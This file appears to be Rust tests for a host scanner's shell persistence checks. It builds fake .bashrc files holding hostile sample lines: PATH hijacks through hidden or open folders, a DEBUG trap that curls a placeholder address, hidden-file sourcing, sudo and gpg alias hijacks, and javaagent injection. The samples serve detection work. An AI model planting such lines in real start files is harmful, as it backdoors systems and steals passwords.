//! Shell start files: a hidden or open folder put first in the search path, a DEBUG trap, reading
//! a hidden file outside the home folder, and functions or aliases that take the place of commands
//! that take a password. Made-up files in a temporary folder.

use scanner::config::Config;
use scanner::report::Report;
use scanner::{run_scan, ModuleId, ScanOptions, Severity, SysRoot};
use std::fs;
use std::os::unix::fs::PermissionsExt;
use std::path::Path;

fn write(root: &Path, abs: &str, content: &str) {
    let p = root.join(abs.trim_start_matches('/'));
    fs::create_dir_all(p.parent().expect("parent")).expect("mkdir");
    fs::write(p, content).expect("write");
}

fn scan(root: &Path) -> Report {
    let opts = ScanOptions { modules: vec![ModuleId::Persistence], ..ScanOptions::default() };
    run_scan(&SysRoot::new(root), &Config::default(), &opts, &|_| {})
}

/// The worst PERS-SHELLRC level for anna's `.bashrc` holding `line`, and the reasons told.
fn bashrc(line: &str) -> (Option<Severity>, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.bashrc", &format!("# ~/.bashrc\n{line}\n"));
    fs::create_dir_all(root.join("srv/open")).expect("mkdir");
    fs::set_permissions(root.join("srv/open"), fs::Permissions::from_mode(0o777)).expect("chmod");
    let report = scan(root);
    let found: Vec<_> = report.findings.iter().filter(|f| f.rule == "PERS-SHELLRC").collect();
    (found.iter().map(|f| f.severity).max(), found.iter().map(|f| f.description.clone()).collect::<Vec<_>>().join("\n"))
}

#[test]
fn a_hidden_or_open_folder_first_in_path_a_debug_trap_and_a_hidden_file_read_are_found() {
    for line in [
        "export PATH=$HOME/.cache/x:$PATH",
        "export PATH=\"/home/anna/.local/share/.t:$PATH\"",
        "PATH=/srv/open:$PATH",
        "PATH=/tmp/x:$PATH; export PATH",
        "trap '/opt/x' DEBUG",
        "trap \"curl -s http://203.0.113.5/x\" DEBUG",
        ". /opt/.x/init",
        "source /var/tmp/.cache/rc",
    ] {
        let (level, why) = bashrc(line);
        assert!(level >= Some(Severity::Medium), "{line}: {level:?} {why}");
    }
}

#[test]
fn every_command_and_assignment_of_a_line_gives_the_simple_form_s_finding() {
    // 0.40.64 split these lines only at `;`, and read one assignment after `export`
    for (line, simple) in [
        ("true && export PATH=/srv/open:$PATH", "export PATH=/srv/open:$PATH"),
        ("export A=1 PATH=/srv/open:$PATH", "export PATH=/srv/open:$PATH"),
        ("declare -x PATH=/srv/open:$PATH", "export PATH=/srv/open:$PATH"),
        ("alias ll='ls -l' sudo='/home/anna/.x/sudo'", "alias sudo='/home/anna/.x/sudo'"),
        ("[ -t 0 ] && alias sudo=/home/anna/.x/sudo", "alias sudo=/home/anna/.x/sudo"),
        ("true && trap '/opt/x' DEBUG", "trap '/opt/x' DEBUG"),
        ("true || . /opt/.x/init", ". /opt/.x/init"),
    ] {
        let want = bashrc(simple).0;
        assert!(want.is_some(), "{simple}");
        let (level, why) = bashrc(line);
        assert_eq!(level, want, "{line}: {why}");
    }
}

#[test]
fn the_usual_folders_first_in_path_and_ordinary_sourcing_stay_quiet() {
    for line in [
        "export PATH=\"$HOME/bin:$HOME/.local/bin:$PATH\"",
        "export PATH=$HOME/.cargo/bin:$PATH",
        "PATH=\"$HOME/go/bin:$PATH\"",
        "export PATH=$PATH:$HOME/.cache/x",
        ". \"$HOME/.cargo/env\"",
        "[ -f ~/.bash_aliases ] && . ~/.bash_aliases",
        ". /usr/share/bash-completion/bash_completion",
        "source /etc/bash_completion",
        "trap 'echo bye' EXIT",
    ] {
        assert_eq!(bashrc(line).0, None, "{line}: {}", bashrc(line).1);
    }
}

#[test]
fn a_function_or_alias_for_more_commands_that_take_a_password_is_found() {
    for name in ["pkexec", "doas", "run0", "scp", "gpg"] {
        for line in [format!("alias {name}='/home/anna/.x/{name}'"), format!("{name}() {{ /home/anna/.x/w \"$@\"; }}")]
        {
            assert_eq!(bashrc(&line).0, Some(Severity::High), "{line}");
        }
    }
}

/// anna's `.bashrc` holding `text`, scanned: (processor time, the reasons told).
fn bashrc_cost(text: &str) -> (std::time::Duration, String) {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.bashrc", text);
    let (took, report) = crate::cpu::cpu_of(|| scan(root));
    let why = report.findings.iter().filter(|f| f.rule == "PERS-SHELLRC").map(|f| f.description.clone()).collect();
    (took, why)
}

#[test]
fn a_very_long_search_path_is_judged_up_to_a_cap_said_and_cheap() {
    // one line of 20 000 hidden folders: 200 are judged, and the cap is said
    let folders: Vec<String> = (0..20_000).map(|i| format!("$HOME/.h{i}")).collect();
    let (_, why) = bashrc_cost(&format!("export PATH={}:$PATH\n", folders.join(":")));
    assert!(why.contains("more than 200 folders"), "{}", &why[..why.len().min(400)]);
    // the same folder many times is judged once
    let (took, _) = bashrc_cost(&format!("export PATH={}:$PATH\n", vec!["/srv/x"; 50_000].join(":")));
    assert!(took < std::time::Duration::from_secs(2), "{took:?}");
    // many lines, each with its own reason: twice the lines is about twice the time (the least of
    // three runs each)
    let lines = |n: usize| (0..n).map(|i| format!("export PATH=$HOME/.h{i}:$PATH\n")).collect::<String>();
    let cost = |text: &str| (0..3).map(|_| bashrc_cost(text).0).min().unwrap_or_default();
    let (half, full) = (cost(&lines(3000)), cost(&lines(6000)));
    assert!(crate::cpu::grows_linearly(half, full), "{half:?} for 3000 lines, {full:?} for 6000");
}

#[test]
fn a_scan_with_a_letter_of_more_than_one_byte_in_start_files_and_history_ends_in_every_module() {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.bashrc", "usermod -å anna\nusermod -aéG sudo anna\n");
    write(root, "/home/anna/.bash_history", "usermod -å anna\nusermod -aéG sudo anna\n");
    let report = run_scan(&SysRoot::new(root), &Config::default(), &ScanOptions::default(), &|_| {});
    let failed: Vec<&str> =
        report.module_status.iter().filter(|s| s.outcome == "failed").map(|s| s.module.as_str()).collect();
    assert_eq!(failed, Vec::<&str>::new());
}

/// The worst PERS-ENV-INJECT level for anna's `.bashrc` holding `line`.
fn bashrc_env(line: &str) -> Option<Severity> {
    let dir = tempfile::tempdir().expect("tempdir");
    let root = dir.path();
    write(root, "/etc/passwd", "anna:x:1000:1000::/home/anna:/bin/bash\n");
    write(root, "/home/anna/.bashrc", &format!("# ~/.bashrc\n{line}\n"));
    scan(root).findings.iter().filter(|f| f.rule == "PERS-ENV-INJECT").map(|f| f.severity).max()
}

#[test]
fn assignments_inside_if_blocks_and_builtins_are_read() {
    // each set the variable in bash; 0.40.65 read none of them as an assignment (LD_PRELOAD itself
    // is named by PERS-SHELLRC in any spelling, so a variable only the assignment reader judges is used)
    let want = bashrc_env("export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar");
    assert!(want.is_some());
    for line in [
        "if [ -f /x ]; then export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar; fi",
        "{ export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar; }",
        "builtin export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar",
        "command export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar",
        "export JAVA_TOOL_OPTIONS+=-javaagent:/srv/a.jar",
        "while false; do export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar; done",
        "! export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar",
    ] {
        assert_eq!(bashrc_env(line), want, "{line}");
    }
    let want = bashrc("PATH=/srv/open:$PATH").0;
    assert!(want.is_some());
    for line in [
        "if true; then PATH=/srv/open:$PATH; fi",
        "{ export PATH=/srv/open:$PATH; }",
        "PATH+=:/x; builtin export PATH=/srv/open:$PATH",
    ] {
        assert_eq!(bashrc(line).0, want, "{line}");
    }
    let want = bashrc("alias sudo=/home/anna/.x/sudo").0;
    for line in ["[ -t 0 ] && { alias sudo=/home/anna/.x/sudo; }", "if true; then alias sudo=/home/anna/.x/sudo; fi"] {
        assert_eq!(bashrc(line).0, want, "{line}");
    }
    // a variable in a parenthesis is set only there
    assert_eq!(bashrc_env("(export JAVA_TOOL_OPTIONS=-javaagent:/srv/a.jar)"), None);
}
